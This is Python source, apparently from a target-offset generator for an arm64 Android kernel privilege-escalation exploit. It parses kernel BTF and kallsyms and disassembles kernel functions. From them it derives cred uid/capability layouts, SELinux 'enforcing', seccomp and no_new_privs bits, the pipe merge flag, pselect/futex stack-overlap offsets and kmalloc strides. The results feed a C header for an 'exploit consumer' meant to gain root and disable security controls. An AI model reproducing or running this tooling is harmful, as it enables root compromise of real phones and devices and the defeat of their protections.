        elif typ.kind in {"TYPEDEF", "VOLATILE", "CONST", "RESTRICT", "TYPE_TAG"}:
            check_ref(typ.size_type, where, True)
        elif typ.kind in {"FUNC", "VAR", "DECL_TAG"}:
            check_ref(typ.size_type, where, False)
        elif typ.kind == "FUNC_PROTO":
            check_ref(typ.size_type, where + "/return", True)
            for index, (name, param_type) in enumerate(typ.params):
                if param_type == 0 and (name != "" or index != len(typ.params) - 1):
                    fail(f"BTF {where} 非末尾/具名参数非法引用 void")
                check_ref(
                    param_type, where + f"/param[{index}]",
                    name == "" and index == len(typ.params) - 1,
                )
        elif typ.kind in {"STRUCT", "UNION"}:
            for member in typ.members:
                check_ref(member.type_id, where + f"/{member.name}", False)
        elif typ.kind == "ARRAY" and typ.array:
            check_ref(typ.array[0], where + "/element", False)
            check_ref(typ.array[1], where + "/index", False)
        elif typ.kind == "DATASEC":
            for var_type, _, _ in typ.datasec:
                check_ref(var_type, where + "/var", False)
                target = types[var_type]
                if target is None or target.kind != "VAR":
                    fail(f"BTF {where} DATASEC 条目不引用 VAR")
    return BTFInfo(off, max(type_end, str_end), type_len, str_len, types)


def locate_btf(data: bytes, kallsyms: KallsymsInfo) -> BTFInfo:
    candidates: list[BTFInfo] = []
    pos = 0
    magic = b"\x9f\xeb\x01\x00"
    while True:
        pos = data.find(magic, pos)
        if pos < 0:
            break
        try:
            parsed = parse_btf_at(data, pos)
        except GenerationError:
            pos += 1
            continue
        if parsed.type_len > 0x1000 and parsed.str_len > 0x1000:
            candidates.append(parsed)
        pos += 1
    if len(candidates) != 1:
        fail(
            "有效 vmlinux BTF 候选不唯一: "
            + repr([(hex(c.offset), c.type_len, c.str_len) for c in candidates])
        )
    result = candidates[0]
    start = kallsyms.one("__start_BTF")
    stop = kallsyms.one("__stop_BTF")
    if result.offset != start or result.end != stop:
        fail(
            "BTF blob 未与 kallsyms __start_BTF/__stop_BTF 闭合: "
            f"parsed=[0x{result.offset:x},0x{result.end:x}), "
            f"symbols=[0x{start:x},0x{stop:x})"
        )
    return result


def validate_btf_consumer_layout(btf: BTFInfo) -> None:
    """Validate widths/contiguity required by the exploit consumer."""

    def require_size(struct_name: str, field_name: str, expected: int) -> None:
        actual = btf.direct_field_size(struct_name, field_name)
        if actual != expected:
            fail(
                f"消费端字段宽度不兼容: {struct_name}.{field_name} "
                f"size={actual}, expected={expected}"
            )

    require_size("lsm_blob_sizes", "lbs_cred", 4)
    id_fields = ("uid", "gid", "suid", "sgid", "euid", "egid", "fsuid", "fsgid")
    id_base = btf.field("cred", id_fields[0])
    for index, name in enumerate(id_fields):
        require_size("cred", name, 4)
        if btf.field("cred", name) != id_base + index * 4:
            fail("cred uid/gid 八字段不再是消费端要求的连续 32 字节")
    cap_fields = (
        "cap_inheritable", "cap_permitted", "cap_effective", "cap_bset", "cap_ambient",
    )
    cap_base = btf.field("cred", cap_fields[0])
    for index, name in enumerate(cap_fields):
        require_size("cred", name, 8)
        if btf.field("cred", name) != cap_base + index * 8:
            fail("cred 五组 capability 不再是消费端要求的连续 40 字节")
    require_size("cred", "securebits", 4)
    require_size("cred", "security", 8)
    require_size("selinux_state", "enforcing", 1)
    for name, expected in (
        ("pid", 4), ("tgid", 4), ("atomic_flags", 8),
        ("real_cred", 8), ("cred", 8),
    ):
        require_size("task_struct", name, expected)
    require_size("thread_info", "flags", 8)
    for name, expected in (("mode", 4), ("filter_count", 4), ("filter", 8)):
        require_size("seccomp", name, expected)
    for name in ("osid", "sid"):
        require_size("task_security_struct", name, 4)
    for name in ("uclamp_req", "uclamp"):
        require_size("task_struct", name, 8)
    for name in (
        "owner", "llseek", "read", "write", "read_iter", "write_iter",
        "unlocked_ioctl", "compat_ioctl", "mmap", "open", "release",
        "splice_read", "show_fdinfo",
    ):
        require_size("file_operations", name, 8)
    require_size("miscdevice", "fops", 8)


PROFILE_FIELDS = {
    "p0_phys_offset",
    "p0_kernel_phys_load",
    "target_device_path",
    "direct_root_cpu",
}
PSELECT_ROUTE_NFDS = 320


def load_profile(path: Path) -> dict[str, Any]:
    try:
        raw = json.loads(path.read_text(encoding="utf-8"))
    except (OSError, json.JSONDecodeError) as exc:
        raise GenerationError(f"profile JSON 读取失败: {exc}") from exc
    if not isinstance(raw, dict):
        fail("profile JSON 顶层必须是对象")
    missing = sorted(PROFILE_FIELDS - set(raw))
    unknown = sorted(set(raw) - PROFILE_FIELDS)
    if missing or unknown:
        fail(f"profile 必须且只能包含四个字段: missing={missing}, unknown={unknown}")

    profile = {
        "p0_phys_offset": parse_int(raw["p0_phys_offset"], "p0_phys_offset"),
        "p0_kernel_phys_load": parse_int(raw["p0_kernel_phys_load"], "p0_kernel_phys_load"),
        "target_device_path": str(raw["target_device_path"]),
        "direct_root_cpu": parse_int(raw["direct_root_cpu"], "direct_root_cpu"),
    }
    path_text = profile["target_device_path"]
    if not path_text.startswith("/dev/") or not re.fullmatch(r"/[A-Za-z0-9_./-]+", path_text):
        fail("target_device_path 必须是 /dev/... 绝对路径")
    return profile


def complete_profile(
    profile: dict[str, Any],
    config: dict[str, str],
    image_size: int,
) -> dict[str, Any]:
    va_bits = int(config["CONFIG_ARM64_VA_BITS"], 0)
    page_offset = ((1 << 64) - (1 << va_bits)) & ((1 << 64) - 1)
    pa_bits = int(config["CONFIG_ARM64_PA_BITS"], 0)
    max_phys = 1 << pa_bits
    if profile["p0_phys_offset"] & 0xfff or profile["p0_kernel_phys_load"] & 0xfff:
        fail("两个物理地址必须 4K 对齐")
    if profile["p0_kernel_phys_load"] < profile["p0_phys_offset"]:
        fail("p0_kernel_phys_load 小于 p0_phys_offset")
    if profile["p0_kernel_phys_load"] + image_size > max_phys:
        fail("kernel Image 超出物理地址位宽")
    if profile["direct_root_cpu"] >= int(config["CONFIG_NR_CPUS"], 0):
        fail("direct_root_cpu 超出 CONFIG_NR_CPUS")
    return {**profile, "p0_page_offset": page_offset}


def run_objdump(
    tool: str,
    kernel_path: Path,
    start: int,
    stop: int,
) -> str:
    executable = shutil.which(tool) if os.sep not in tool else tool
    if not executable or not Path(executable).exists():
        fail(f"找不到 llvm-objdump: {tool}")
    if stop <= start or stop - start > 0x20000:
        fail(f"反汇编范围非法: 0x{start:x}..0x{stop:x}")
    proc = subprocess.run(
        [
            str(executable), "-d", "--triple=aarch64",
            f"--start-address=0x{start:x}", f"--stop-address=0x{stop:x}",
            str(kernel_path),
        ],
        text=True,
        stdout=subprocess.PIPE,
        stderr=subprocess.PIPE,
        check=False,
    )
    if proc.returncode != 0:
        fail(f"llvm-objdump 失败: {proc.stderr.strip()}")
    if "Disassembly of section" not in proc.stdout:
        fail("llvm-objdump 未产生有效反汇编")
    return proc.stdout


def symbol_stop(kallsyms: KallsymsInfo, start: int, cap: int) -> int:
    higher = sorted({off for _, _, _, off in kallsyms.symbols if off > start})
    return min(start + cap, higher[0] if higher else start + cap)


def disassemble_symbol(
    tool: str,
    kernel_path: Path,
    kallsyms: KallsymsInfo,
    name: str,
    cap: int,
) -> str:
    start = kallsyms.one(name)
    return run_objdump(tool, kernel_path, start, symbol_stop(kallsyms, start, cap))


def first_sp_frame(text: str, name: str) -> int:
    matches = re.findall(r"\bsub\s+sp,\s*sp,\s*#0x([0-9a-f]+)", text, re.I)
    if not matches:
        # 也接受 pre-index stp 的小栈帧，但本 pselect/futex 路线应为显式 sub。
        fail(f"{name} 未找到 sub sp,sp,#imm 栈帧")
    return int(matches[0], 16)


def has_direct_call(text: str, target: int) -> bool:
    return bool(re.search(rf"\bbl\s+0x{target:x}\b", text, re.I))


def validate_frame_live_at(text: str, anchor: str, name: str) -> None:
    """Prove the first explicit frame allocation is still live at one anchor."""
    lines = text.splitlines()
    anchors = [index for index, line in enumerate(lines) if re.search(anchor, line, re.I)]
    if len(anchors) != 1:
        fail(f"{name} 栈帧 anchor 候选不唯一: {len(anchors)}")
    anchor_index = anchors[0]
    subs = [
        index for index, line in enumerate(lines[:anchor_index])
        if re.search(r"\bsub\s+sp,\s*sp,\s*#0x[0-9a-f]+", line, re.I)
    ]
    if len(subs) != 1:
        fail(f"{name} 在 anchor 前的显式 SP frame 数不是 1")
    for line in lines[subs[0] + 1:anchor_index]:
        if re.search(r"\b(?:add|sub)\s+sp,\s*sp,", line, re.I):
            fail(f"{name} 在 anchor 前再次调整 SP")
        if re.search(r"\[[ ]*sp\],\s*#0x[0-9a-f]+", line, re.I):
            fail(f"{name} 在 anchor 前出现 SP post-index 恢复")


def derive_pselect_layout(
    objdump: str,
    kernel_path: Path,
    kallsyms: KallsymsInfo,
    btf: BTFInfo,
    route_nfds: int,
) -> tuple[dict[str, int], dict[str, str]]:
    names = {
        "pselect_wrapper": "__arm64_sys_pselect6",
        "pselect_core": "core_sys_select",
        "futex_wrapper": "__arm64_sys_futex",
        "futex_dispatch": "do_futex",
        "futex_wait": "futex_wait_requeue_pi",
    }
    dis = {
        key: disassemble_symbol(objdump, kernel_path, kallsyms, name, 0x2000)
        for key, name in names.items()
    }
    if not has_direct_call(dis["pselect_wrapper"], kallsyms.one(names["pselect_core"])):
        fail("__arm64_sys_pselect6 未直接调用 core_sys_select")
    if not has_direct_call(dis["futex_wrapper"], kallsyms.one(names["futex_dispatch"])):
        fail("__arm64_sys_futex 未直接调用 do_futex")
    if not has_direct_call(dis["futex_dispatch"], kallsyms.one(names["futex_wait"])):
        fail("do_futex 未直接调用 futex_wait_requeue_pi")
    validate_frame_live_at(
        dis["pselect_wrapper"],
        rf"\bbl\s+0x{kallsyms.one(names['pselect_core']):x}\b",
        names["pselect_wrapper"],
    )
    validate_frame_live_at(
        dis["futex_wrapper"],
        rf"\bbl\s+0x{kallsyms.one(names['futex_dispatch']):x}\b",
        names["futex_wrapper"],
    )
    validate_frame_live_at(
        dis["futex_dispatch"],
        rf"\bbl\s+0x{kallsyms.one(names['futex_wait']):x}\b",
        names["futex_dispatch"],
    )
    frames = {key: first_sp_frame(text, names[key]) for key, text in dis.items()}
    pi_tree = btf.field("rt_mutex_waiter", "pi_tree")
    waiter_candidates: list[tuple[str, int]] = []
    for reg, imm_text in re.findall(
        r"\badd\s+(x\d+),\s*sp,\s*#0x([0-9a-f]+)", dis["futex_wait"], re.I
    ):
        imm = int(imm_text, 16)
        if re.search(
            rf"\badd\s+x\d+,\s*{re.escape(reg)},\s*#0x{pi_tree:x}\b",
            dis["futex_wait"], re.I,
        ):
            waiter_candidates.append((reg.lower(), imm))
    waiter_candidates = list(dict.fromkeys(waiter_candidates))
    if len(waiter_candidates) != 1:
        fail(f"futex waiter 栈局部候选不唯一: {waiter_candidates}")
    waiter_reg, waiter_local = waiter_candidates[0]
    validate_frame_live_at(
        dis["futex_wait"],
        rf"\badd\s+{re.escape(waiter_reg)},\s*sp,\s*#0x{waiter_local:x}\b",
        names["futex_wait"],
    )
    wake_off = btf.field("rt_mutex_waiter", "wake_state")
    for required in (waiter_local, waiter_local + wake_off):
        if not re.search(rf"\[sp,\s*#0x{required:x}\]", dis["futex_wait"], re.I):
            fail("futex waiter 候选未被真实字段 store 交叉验证")
    add_sp: list[tuple[str, int]] = [
        (reg.lower(), int(imm, 16))
        for reg, imm in re.findall(
            r"\badd\s+(x\d+),\s*sp,\s*#0x([0-9a-f]+)", dis["pselect_core"], re.I
        )
    ]
    buffer_candidates: set[int] = set()
    for reg, imm in add_sp:
        if not re.search(rf"\bmov\s+{re.escape(reg)},\s*x0\b", dis["pselect_core"], re.I):
            continue
        peers = {peer for peer, peer_imm in add_sp if peer_imm == imm and peer != reg}
        if any(
            re.search(rf"\bcmp\s+{re.escape(reg)},\s*{re.escape(peer)}\b", dis["pselect_core"], re.I)
            or re.search(rf"\bcmp\s+{re.escape(peer)},\s*{re.escape(reg)}\b", dis["pselect_core"], re.I)
            for peer in peers
        ):
            buffer_candidates.add(imm)
    if len(buffer_candidates) != 1:
        fail(f"core_sys_select 栈 fdset buffer 候选不唯一: {sorted(buffer_candidates)}")
    pselect_buffer = next(iter(buffer_candidates))
    buffer_regs = sorted({
        reg for reg, imm in add_sp
        if imm == pselect_buffer
        and re.search(rf"\bmov\s+{re.escape(reg)},\s*x0\b", dis["pselect_core"], re.I)
    })
    if not buffer_regs:
        fail("core_sys_select 栈 buffer 没有输出寄存器")
    for buffer_reg in buffer_regs:
        validate_frame_live_at(
            dis["pselect_core"],
            rf"\badd\s+{re.escape(buffer_reg)},\s*sp,\s*#0x{pselect_buffer:x}\b",
            f"{names['pselect_core']}/{buffer_reg}",
        )
    fds_bytes = ((route_nfds + 63) // 64) * 8
    threshold_matches = [
        int(x, 16)
        for x in re.findall(r"\bcmp\s+x\d+,\s*#0x([0-9a-f]+)", dis["pselect_core"], re.I)
    ]
    if not any(fds_bytes < threshold <= fds_bytes + 8 for threshold in threshold_matches):
        fail("core_sys_select 未证明 profile nfds 走当前栈 fdset 路线")
    pselect_word0 = -frames["pselect_wrapper"] - frames["pselect_core"] + pselect_buffer
    futex_waiter = (
        -frames["futex_wrapper"]
        - frames["futex_dispatch"]
        - frames["futex_wait"]
        + waiter_local
    )
    delta = futex_waiter - pselect_word0
    if delta < 0 or delta % 8:
        fail(f"pselect/futex 栈重叠差不是非负 qword: {delta}")
    shift = delta // 8
    if shift > 16:
        fail(f"PSELECT_WAITER_WORD_SHIFT 异常过大: {shift}")
    result = {
        "PSELECT_WAITER_WORD_SHIFT": shift,
        "WAITER_LOCAL_OFF": waiter_local,
        "pselect_word0_relative": pselect_word0,
        "futex_waiter_relative": futex_waiter,
        "pselect_buffer_off": pselect_buffer,
        "pselect_route_nfds": route_nfds,
        "fds_bytes": fds_bytes,
        **{f"frame_{key}": value for key, value in frames.items()},
    }
    return result, dis


def derive_tif_seccomp_bit(text: str, task_seccomp_off: int) -> int:
    if not re.search(rf"\bstr\s+w1,\s*\[x0,\s*#0x{task_seccomp_off:x}\]", text, re.I):
        fail("seccomp_assign_mode 未按 BTF task.seccomp offset 写 mode")
    aliases = set(re.findall(r"\bmov\s+(x\d+),\s*x0\b", text, re.I))
    if len(aliases) != 1:
        fail("seccomp_assign_mode 的 task 参数别名不唯一")
    task_reg = next(iter(aliases)).lower()
    lines = text.splitlines()
    set_masks: set[int] = set()
    llsc_masks: set[int] = set()
    for index, line in enumerate(lines):
        mov = re.search(r"\bmov\s+w(\d+),\s*#0x([0-9a-f]+)", line, re.I)
        if mov:
            value = int(mov.group(2), 16)
            nearby = "\n".join(lines[index + 1:index + 4])
            if is_power_of_two(value) and re.search(
                rf"\bstset\s+x{mov.group(1)},\s*\[{task_reg}\]", nearby, re.I
            ):
                set_masks.add(value)
        orr = re.search(r"\borr\s+(x\d+),\s*\1,\s*#0x([0-9a-f]+)", line, re.I)
        if orr:
            value = int(orr.group(2), 16)
            nearby = "\n".join(lines[index + 1:index + 4])
            if is_power_of_two(value) and re.search(
                rf"\bstxr\s+w\d+,\s*{orr.group(1)},\s*\[{task_reg}\]", nearby, re.I
            ):
                llsc_masks.add(value)
    masks = set_masks & llsc_masks
    if len(masks) != 1:
        fail(
            f"TIF_SECCOMP 同一 task.flags 数据流候选不唯一: "
            f"atomic={sorted(set_masks)}, llsc={sorted(llsc_masks)}"
        )
    mask = next(iter(masks))
    return mask.bit_length() - 1


def derive_pfa_no_new_privs_bit(text: str, atomic_flags_off: int) -> int:
    current_regs = set(re.findall(r"\bmrs\s+(x\d+),\s*SP_EL0\b", text, re.I))
    lines = text.splitlines()
    read_masks: set[int] = set()
    write_masks: set[int] = set()
    for base in current_regs:
        for index, line in enumerate(lines):
            load = re.search(
                rf"\bldr\s+(x\d+),\s*\[{base},\s*#0x{atomic_flags_off:x}\]", line, re.I
            )
            if load:
                nearby = "\n".join(lines[index + 1:index + 4])
                match = re.search(
                    rf"\band\s+x0,\s*{load.group(1)},\s*#0x([0-9a-f]+)", nearby, re.I
                )
                if match and is_power_of_two(int(match.group(1), 16)):
                    read_masks.add(int(match.group(1), 16))
            address = re.search(
                rf"\badd\s+(x\d+),\s*{base},\s*#0x{atomic_flags_off:x}", line, re.I
            )
            if address:
                nearby_lines = lines[index + 1:index + 7]
                for j, candidate in enumerate(nearby_lines):
                    mov = re.search(r"\bmov\s+w(\d+),\s*#0x([0-9a-f]+)", candidate, re.I)
                    if not mov:
                        continue
                    value = int(mov.group(2), 16)
                    tail = "\n".join(nearby_lines[j + 1:j + 4])
                    if is_power_of_two(value) and re.search(
                        rf"\bstset\s+x{mov.group(1)},\s*\[{address.group(1)}\]", tail, re.I
                    ):
                        write_masks.add(value)
    masks = read_masks & write_masks
    if len(masks) != 1:
        fail(
            "PFA_NO_NEW_PRIVS current->atomic_flags 数据流不唯一: "
            f"read={sorted(read_masks)}, write={sorted(write_masks)}"
        )
    mask = next(iter(masks))
    return mask.bit_length() - 1


def derive_pipe_merge_flag(text: str, flags_off: int, pipe_buffer_size: int) -> int:
    matches: set[int] = set()
    lines = text.splitlines()
    for i, line in enumerate(lines):
        load = re.search(
            rf"\bldrb\s+(w\d+),\s*\[x\d+,\s*#0x{flags_off:x}\]", line, re.I
        )
        if not load:
            continue
        reg = load.group(1)
        nearby = "\n".join(lines[i + 1:i + 5])
        bit = re.search(rf"\btbz\s+{reg},\s*#0x([0-9a-f]+)", nearby, re.I)
        if bit:
            matches.add(1 << int(bit.group(1), 16))
    if len(matches) != 1:
        fail(f"PIPE_BUF_FLAG_CAN_MERGE 候选不唯一: {sorted(matches)}")
    value = next(iter(matches))
    if not re.search(rf"\bmov\s+w\d+,\s*#0x{pipe_buffer_size:x}\b", text, re.I):
        fail("pipe_write 未用 BTF sizeof(pipe_buffer) 计算 ring 元素")
    stored: set[int] = set()
    for index, line in enumerate(lines):
        mov = re.search(r"\bmov\s+w(\d+),\s*#0x([0-9a-f]+)", line, re.I)
        if not mov:
            continue
        candidate_value = int(mov.group(2), 16)
        window = lines[index + 1:index + 16]
        for j, candidate in enumerate(window):
            csel = re.search(
                rf"\bcsel\s+(w\d+),\s*w{mov.group(1)},\s*w\d+,\s*(?:eq|ne)\b",
                candidate, re.I,
            )
            if not csel:
                continue
            if re.search(
                rf"\bstr\s+{csel.group(1)},\s*\[x\d+,\s*#0x{flags_off:x}\]",
                "\n".join(window[j + 1:j + 4]), re.I,
            ):
                stored.add(candidate_value)
    if stored != {value}:
        fail(
            "pipe_write merge bit 未与新 pipe_buffer.flags store 数据流唯一闭合: "
            f"tested=0x{value:x}, stored={sorted(stored)}"
        )
    return value


def locate_ashmem_fops(
    kernel: bytes,
    kallsyms: KallsymsInfo,
    btf: BTFInfo,
) -> tuple[int, dict[str, int]]:
    fragments = {
        "llseek": "fops_llseek",
        "read_iter": "fops_read_iter",
        "unlocked_ioctl": "fops_ioctl",
        "compat_ioctl": "fops_compat_ioctl",
        "mmap": "fops_mmap",
        "open": "fops_open",
        "release": "fops_release",
        "show_fdinfo": "fops_show_fdinfo",
    }
    wrappers: dict[str, int] = {}
    for field_name, fragment in fragments.items():
        wrappers[field_name] = kallsyms.containing(
            ("kernel10miscdevice", fragment, "ashmem_rust6Ashmem"),
            f"Rust ashmem {fragment}",
        )
    base = kallsyms.relative_base
    ioctl_field = btf.field("file_operations", "unlocked_ioctl")
    needle = struct.pack("<Q", base + wrappers["unlocked_ioctl"])
    candidates: list[int] = []
    pos = 0
    while True:
        pos = kernel.find(needle, pos)
        if pos < 0:
            break
        table = pos - ioctl_field
        if table >= 0 and table % 8 == 0:
            ok = all(
                table + btf.field("file_operations", field_name) + 8 <= len(kernel)
                and u64(kernel, table + btf.field("file_operations", field_name))
                    == base + sym_off
                for field_name, sym_off in wrappers.items()
            )
            if ok:
                candidates.append(table)
        pos += 1
    candidates = sorted(set(candidates))
    if len(candidates) != 1:
        fail(f"Rust ASHMEM_FOPS 静态表候选不唯一: {[hex(x) for x in candidates]}")
    return candidates[0], wrappers


def derive_target_device_fops(
    kernel: bytes,
    kallsyms: KallsymsInfo,
    btf: BTFInfo,
    device_path: str,
) -> tuple[int, int, str, str]:
    """Resolve miscdevice.fops and its table from the /dev node basename."""
    basename = Path(device_path).name
    token = basename.lower().replace("-", "_")
    base = kallsyms.relative_base
    name_field = btf.field("miscdevice", "name")
    fops_field = btf.field("miscdevice", "fops")
    misc_size = btf.size("miscdevice")
    names_by_offset: dict[int, list[str]] = {}
    for _, _, name, off in kallsyms.symbols:
        names_by_offset.setdefault(off, []).append(name)

    matches: list[tuple[int, int, str, str]] = []
    for _, _, misc_name, misc_off in kallsyms.symbols:
        normalized = misc_name.lower().replace("-", "_")
        if token not in normalized or "misc" not in normalized:
            continue
        if misc_off + misc_size > len(kernel):
            continue
        name_ptr = u64(kernel, misc_off + name_field)
        if not (base <= name_ptr < base + len(kernel)):
            continue
        try:
            registered_name = read_cstr(kernel, name_ptr - base)
        except GenerationError:
            continue
        if registered_name != basename:
            continue
        fops_ptr = u64(kernel, misc_off + fops_field)
        fops_off = fops_ptr - base
        for fops_name in names_by_offset.get(fops_off, []):
            fops_normalized = fops_name.lower().replace("-", "_")
            if token in fops_normalized and "fops" in fops_normalized:
                matches.append(
                    (misc_off + fops_field, fops_off, misc_name, fops_name)
                )

    matches = list(dict.fromkeys(matches))
    if len(matches) != 1:
        fail(
            f"无法从 {device_path} 唯一恢复 misc/fops: "
            f"{[(m, f) for _, _, m, f in matches]}"
        )
    return matches[0]


def _materialized_address(text: str, register: str, address: int) -> bool:
    lines = text.splitlines()
    page = address & ~0xFFF
    page_off = address & 0xFFF
    for index, line in enumerate(lines):
        if not re.search(rf"\badrp\s+{register},\s*0x{page:x}\b", line, re.I):
            continue
        nearby = "\n".join(lines[index + 1:index + 4])
        if re.search(
            rf"\badd\s+{register},\s*{register},\s*#0x{page_off:x}\b",
            nearby, re.I,
        ):
            return True
    return False


def derive_nf_logger_registration(
    objdump: str,
    kernel_path: Path,
    kernel: bytes,
    kallsyms: KallsymsInfo,
    btf: BTFInfo,
) -> tuple[dict[str, int], dict[str, str]]:
    register_text = disassemble_symbol(
        objdump, kernel_path, kallsyms, "nf_log_register", 0x800
    )
    init_text = disassemble_symbol(
        objdump, kernel_path, kallsyms, "nfnetlink_log_init", 0x800
    )
    logger = kallsyms.one("nfulnl_logger")
    loggers = kallsyms.one("loggers")
    type_off = btf.field("nf_logger", "type")
    if btf.direct_field_size("nf_logger", "type") != 4:
        fail("nf_logger.type 不是 4 字节 enum")
    logger_type = u32(kernel, logger + type_off)
    ulog_value = btf.enum_value("nf_log_type", "NF_LOG_TYPE_ULOG")
    max_value = btf.enum_value("nf_log_type", "NF_LOG_TYPE_MAX")
    nfproto_unspec = btf.unique_enum_member_value("NFPROTO_UNSPEC")
    if logger_type != ulog_value or not (0 <= ulog_value < max_value):
        fail(
            "nfulnl_logger.type 未与 BTF NF_LOG_TYPE_ULOG 闭合: "
            f"data={logger_type}, enum={ulog_value}, max={max_value}"
        )
    logger_aliases = set(re.findall(r"\bmov\s+(x\d+),\s*x1\b", register_text, re.I))
    if len(logger_aliases) != 1:
        fail("nf_log_register 的 logger 参数别名不唯一")
    logger_reg = next(iter(logger_aliases)).lower()
    type_loads = set(re.findall(
        rf"\bldr\s+w(\d+),\s*\[{logger_reg},\s*#0x{type_off:x}\]",
        register_text, re.I,
    ))
    if len(type_loads) != 1:
        fail("nf_log_register 未从 BTF nf_logger.type 唯一取索引")
    type_reg = next(iter(type_loads))
    base_regs = {
        match.group(1).lower()
        for match in re.finditer(r"\badrp\s+(x\d+),", register_text, re.I)
        if _materialized_address(register_text, match.group(1).lower(), loggers)
    }
    indexed: list[tuple[str, str]] = []
    for base_reg in base_regs:
        for destination, pf_reg in re.findall(
            rf"\badd\s+(x\d+),\s*{base_reg},\s*(x\d+),\s*lsl\s*#4",
            register_text, re.I,
        ):
            if re.search(
                rf"\badd\s+{destination},\s*{destination},\s*x{type_reg},\s*lsl\s*#3",
                register_text, re.I,
            ):
                indexed.append((destination.lower(), pf_reg.lower()))
    indexed = list(dict.fromkeys(indexed))
    if len(indexed) != 1:
        fail(f"nf_log_register 的 loggers[pf][type] 索引数据流不唯一: {indexed}")
    slot_reg, _ = indexed[0]
    if not re.search(
        rf"\bstlr\s+{logger_reg},\s*\[{slot_reg}\]", register_text, re.I
    ):
        fail("nf_log_register 未把同一 logger 参数写入推导槽")
    if not re.search(rf"\bcmp\s+w{type_reg},\s*#0x{max_value:x}\b", register_text, re.I):
        fail("nf_log_register 的 type 上界未与 BTF NF_LOG_TYPE_MAX 闭合")
    target = kallsyms.one("nf_log_register")
    calls = [
        index for index, line in enumerate(init_text.splitlines())
        if re.search(rf"\bbl\s+0x{target:x}\b", line, re.I)
    ]
    if len(calls) != 1:
        fail("nfnetlink_log_init -> nf_log_register 调用不唯一")
    init_lines = init_text.splitlines()
    call_window = "\n".join(init_lines[max(0, calls[0] - 6):calls[0]])
    if nfproto_unspec != 0 or not re.search(r"\bmov\s+w0,\s*wzr\b", call_window, re.I):
        fail("nfnetlink_log_init 未以 BTF NFPROTO_UNSPEC(0) 注册 logger")
    if not _materialized_address(init_text, "x1", logger):
        fail("nfnetlink_log_init x1 未物化 nfulnl_logger 地址")
    slot = loggers + ulog_value * 8  # pf=0，指针槽宽度由 arm64/BTF PTR=8 证明。
    return (
        {
            "loggers": loggers,
            "nfulnl_logger": logger,
            "nf_log_type_ulog": ulog_value,
            "nf_log_type_max": max_value,
            "slot": slot,
            "pf": nfproto_unspec,
            "pointer_size": 8,
        },
        {"nf_log_register": register_text, "nfnetlink_log_init": init_text},
    )


def locate_slide_objects(
    kernel: bytes,
    kallsyms: KallsymsInfo,
    btf: BTFInfo,
    logger_registration: dict[str, int],
) -> dict[str, int]:
    base = kallsyms.relative_base
    logger = kallsyms.one("nfulnl_logger")
    loggers = kallsyms.one("loggers")
    if logger_registration["loggers"] != loggers or logger_registration["nfulnl_logger"] != logger:
        fail("logger registration 语义结果与 kallsyms 对象不闭合")
    loggers_0_1 = logger_registration["slot"]
    sysctl_bootid = kallsyms.one("sysctl_bootid")
    data_field = btf.field("ctl_table", "data")
    procname_field = btf.field("ctl_table", "procname")
    mode_field = btf.field("ctl_table", "mode")
    needle = struct.pack("<Q", base + sysctl_bootid)
    candidates: list[int] = []
    pos = 0
    while True:
        pos = kernel.find(needle, pos)
        if pos < 0:
            break
        entry = pos - data_field
        if entry >= 0 and entry + btf.size("ctl_table") <= len(kernel):
            proc_ptr = u64(kernel, entry + procname_field)
            if base <= proc_ptr < base + len(kernel):
                try:
                    procname = read_cstr(kernel, proc_ptr - base)
                except GenerationError:
                    procname = ""
                if procname == "boot_id" and u16(kernel, entry + mode_field) == 0o444:
                    candidates.append(pos)
        pos += 1
    candidates = sorted(set(candidates))
    if len(candidates) != 1:
        fail(f"random_table boot_id.data 候选不唯一: {[hex(x) for x in candidates]}")
    return {
        "SLIDE_NFULNL_LOGGER_OFF": logger,
        "SLIDE_LOGGERS_0_1_OFF": loggers_0_1,
        "SLIDE_RANDOM_BOOT_ID_DATA_OFF": candidates[0],
        "SLIDE_SYSCTL_BOOTID_OFF": sysctl_bootid,
        "SLIDE_LOGGERS_0_1_ENUM_VALUE": logger_registration["nf_log_type_ulog"],
    }


def derive_security_capable_head(
    kernel: bytes,
    kallsyms: KallsymsInfo,
    btf: BTFInfo,
) -> int:
    table = kallsyms.one("static_calls_table")
    capable = btf.field("lsm_static_calls_table", "capable")
    result = table + capable
    capability_hooks = kallsyms.one("capability_hooks")
    scalls = btf.field("security_hook_list", "scalls")
    static_call_slot = u64(kernel, capability_hooks + scalls)
    expected_slot = kallsyms.relative_base + result
    if static_call_slot != expected_slot:
        fail("security capable 静态调用槽不匹配")
    return result


def derive_kmalloc_pipe_stride(
    kernel: bytes,
    kallsyms: KallsymsInfo,
    btf: BTFInfo,
    alloc_pipe_disasm: str,
) -> tuple[int, dict[str, int]]:
    request = btf.size("pipe_inode_info")
    if not re.search(rf"\bmov\s+w2,\s*#0x{request:x}\b", alloc_pipe_disasm, re.I):
        fail("alloc_pipe_info 的 kmalloc request 未与 BTF sizeof(pipe_inode_info) 闭合")
    if not (8 <= request <= 192):
        fail("当前生成器只实现并验证 <=192 的 kmalloc_size_index 映射")
    size_index = kallsyms.one("kmalloc_size_index")
    index_slot = (request - 1) // 8
    if size_index + index_slot >= len(kernel):
        fail("kmalloc_size_index 越界")
    bucket_index = kernel[size_index + index_slot]
    info_base = kallsyms.one("kmalloc_info")
    info_size = btf.size("kmalloc_info_struct")
    size_field = btf.field("kmalloc_info_struct", "size")
    entry = info_base + bucket_index * info_size
    if entry + size_field + 8 > len(kernel):
        fail("kmalloc_info bucket 越界")
    stride = u64(kernel, entry + size_field)
    if stride < request or stride > 4096 or stride & 7:
        fail(f"kmalloc_info 推出的 pipe stride 非法: 0x{stride:x}")
    return stride, {
        "request": request,
        "size_index_slot": index_slot,
        "bucket_index": bucket_index,
        "kmalloc_info_entry": entry,
        "stride": stride,
    }


class TargetHeader:
    def __init__(self) -> None:
        self.sections: list[tuple[str, list[tuple[str, str]]]] = []

    def section(self, title: str) -> None:
        self.sections.append((title, []))

    def add(self, name: str, value: str) -> None:
        if not self.sections:
            fail("内部错误：添加宏前没有 section")
        if any(name == old for _, items in self.sections for old, _ in items):
            fail(f"内部错误：重复宏 {name}")
        self.sections[-1][1].append((name, value))

    def number(self, name: str, value: int, suffix: str = "", decimal: bool = False) -> None:
        self.add(name, f"{value}{suffix}" if decimal else f"0x{value:x}{suffix}")

    def render(self) -> str:
        lines = [
            "/* Generated by generate_target.py; do not copy offsets by hand. */",
            "#ifndef TARGET_H",
            "#define TARGET_H",
            "",
        ]
        for index, (title, items) in enumerate(self.sections):
            lines.append(f"/* {title} */")
            lines.extend(f"#define {name} {value}" for name, value in items)
            if index + 1 < len(self.sections):
                lines.append("")
        lines.extend(["", "#endif", ""])
        return "\n".join(lines)


